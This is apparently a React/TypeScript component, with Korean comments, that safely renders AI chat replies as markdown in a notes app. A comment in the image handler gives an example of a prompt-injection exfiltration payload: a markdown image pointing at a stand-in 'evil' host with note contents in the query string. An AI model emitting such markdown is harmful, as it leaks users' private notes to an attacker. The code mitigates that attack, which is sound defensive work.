import { memo, useMemo, useState, type MouseEvent, type ReactNode } from "react";
import { MarkdownManager } from "@tiptap/markdown";
import { renderToReactElement } from "@tiptap/static-renderer/pm/react";
import { PREVIEW_EXTENSIONS } from "../../../lib/editorExtensions";
import { openExternalUrl } from "../../../lib/urls";
import { t } from "../../../i18n/t";
import { ChecklistWithChip, FormatBlock, TableWithChip } from "./formats/FormatBlocks";
import { isFormatLang } from "./formats/parse";

/**
 * 챗 메시지 마크다운 — 에디터 없이 그린다(PLAN-2026-10-30 W1). 노트 미리보기와 같은 확장 세트
 * (`PREVIEW_EXTENSIONS`)로 파싱하고 `@tiptap/static-renderer` 가 React 요소로 만든다 — 메시지마다
 * TipTap 인스턴스를 띄우던 `MarkdownBody` 의 50턴 = 에디터 50개를 없앤다. HTML 문자열을 끼워 넣지
 * 않으므로(React 요소) 스키마에 없는 속성(onerror·onclick)과 태그(script·iframe)는 남지 않는다.
 * Link 의 href 검증(javascript: → "")도 같은 확장이라 그대로다.
 *
 * NodeView 를 쓰는 노드만 손으로 그린다: 코드 블록(복사 버튼), 체크박스(읽기 전용), 이미지(원격만).
 * ponytail: 코드 블록 구문 강조 없음 — 설치된 hast→React 변환기가 없다. 필요해지면 lowlight hast 를
 * 직접 걸어 React 요소로 바꾼다.
 * ponytail: 이미지는 http(s) 만 — 첨부 상대 경로는 `useAttachmentsBase` 비동기 해석이 필요하다(챗 답에
 * 첨부 이미지가 올 일이 거의 없다). 그 외는 대체 글자로.
 * DateMark·FootnoteMark 는 **현재 노트**를 대상으로 동작하는 마크라 챗에선 모양만 그리고 클릭은 걸지 않는다.
 */

const manager = new MarkdownManager({ extensions: PREVIEW_EXTENSIONS });

function CodeBlock({ code, language }: { code: string; language?: string }) {
  const [copied, setCopied] = useState(false);
  const label = t(copied ? "editor.code_copied" : "editor.code_copy");
  return (
    <div className="brise-code-block">
      <pre>
        <code className={language ? `language-${language}` : undefined}>{code}</code>
      </pre>
      <button
        type="button"
        className="brise-code-block-copy"
        title={label}
        aria-label={label}
        data-copied={String(copied)}
        onClick={() => {
          navigator.clipboard.writeText(code).then(
            () => {
              setCopied(true);
              setTimeout(() => setCopied(false), 1600);
            },
            () => {
              // silent-ok: 클립보드 거부(권한·포커스) — 버튼 문구가 안 바뀌는 것으로 충분하다.
            },
          );
        }}
      >
        {label}
      </button>
    </div>
  );
}

const nodeMapping = {
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  codeBlock: ({ node }: { node: any }) => (
    <CodeBlock code={node.textContent} language={node.attrs?.language || undefined} />
  ),
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  taskItem: ({ node, children }: { node: any; children?: ReactNode }) => {
    const checked = !!node.attrs?.checked;
    return (
      <li data-type="taskItem" data-checked={String(checked)}>
        <label>
          <input type="checkbox" checked={checked} readOnly disabled aria-label={node.textContent} />
          <span />
        </label>
        <div>{children}</div>
      </li>
    );
  },
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  image: ({ node }: { node: any }) => {
    const src = String(node.attrs?.src ?? "");
    const alt = String(node.attrs?.alt ?? "");
    // 원격 이미지는 자동으로 불러오지 않는다 — 모바일/브라우저 표면엔 CSP 가 없어, 주입된 프롬프트가
    // `![x](https://evil/?q=노트내용)` 로 노트를 URL 에 실어 보내는 경로가 된다. 링크로만 보이고 눌러야 연다.
    if (!/^https?:\/\//i.test(src)) return alt ? <span>[{alt}]</span> : null;
    return (
      <a href={src} rel="noreferrer noopener" className="chat-md__remote-image">
        {alt || src.replace(/^https?:\/\//i, "").split("/")[0]}
      </a>
    );
  },
};

/** 링크 클릭 한 곳 — note:// 는 앱 안 이동, http(s) 는 OS 브라우저, 나머지는 아무것도 안 한다. */
function onLinkClick(e: MouseEvent<HTMLDivElement>, onOpenNote?: (id: string) => void) {
  const anchor = (e.target as HTMLElement).closest?.("a");
  if (!anchor) return;
  e.preventDefault();
  const href = anchor.getAttribute("href") ?? "";
  if (href.startsWith("note://")) onOpenNote?.(href.slice("note://".length));
  else if (/^https?:\/\//i.test(href)) void openExternalUrl(href);
}

/**
 * 답변 양식(W8) 매핑 — AI 답에만 켠다(`formats`). 이름 붙은 펜스 블록은 양식 화면으로, 일반 표·작업 목록은 칩을 단 틀로.
 * 블록이 깨지면 FormatBlock 이 같은 코드 블록(fallback)을 그대로 돌려준다.
 */
const formatMapping = {
  ...nodeMapping,
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  codeBlock: ({ node }: { node: any }) => {
    const lang = node.attrs?.language || undefined;
    const plain = <CodeBlock code={node.textContent} language={lang} />;
    return isFormatLang(lang) ? <FormatBlock lang={lang} code={node.textContent} fallback={plain} /> : plain;
  },
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  table: ({ node, children }: { node: any; children?: ReactNode }) => {
    const matrix: string[][] = [];
    node.forEach((row: any) => {
      const cells: string[] = [];
      row.forEach((cell: any) => cells.push(cell.textContent.trim()));
      matrix.push(cells);
    });
    return <TableWithChip matrix={matrix}>{children}</TableWithChip>;
  },
  // eslint-disable-next-line @typescript-eslint/no-explicit-any
  taskList: ({ node, children }: { node: any; children?: ReactNode }) => {
    const items: { text: string; checked: boolean }[] = [];
    node.forEach((item: any) => items.push({ text: item.textContent.trim(), checked: !!item.attrs?.checked }));
    return <ChecklistWithChip items={items}>{children}</ChecklistWithChip>;
  },
};

export const ChatMarkdown = memo(function ChatMarkdown({
  text,
  onOpenNote,
  formats = false,
}: {
  text: string;
  onOpenNote?: (id: string) => void;
  /** AI 답 전용 — 답변 양식 블록·표·체크리스트에 화면과 칩을 단다(PLAN-2026-10-30 W8). */
  formats?: boolean;
}) {
  const body = useMemo(
    () =>
      renderToReactElement({
        extensions: PREVIEW_EXTENSIONS,
        content: manager.parse(text),
        options: { nodeMapping: formats ? formatMapping : nodeMapping },
      }),
    [text, formats],
  );
  return (
    <div className="mdbody chat-md" onClick={(e) => onLinkClick(e, onOpenNote)}>
      {body}
    </div>
  );
});
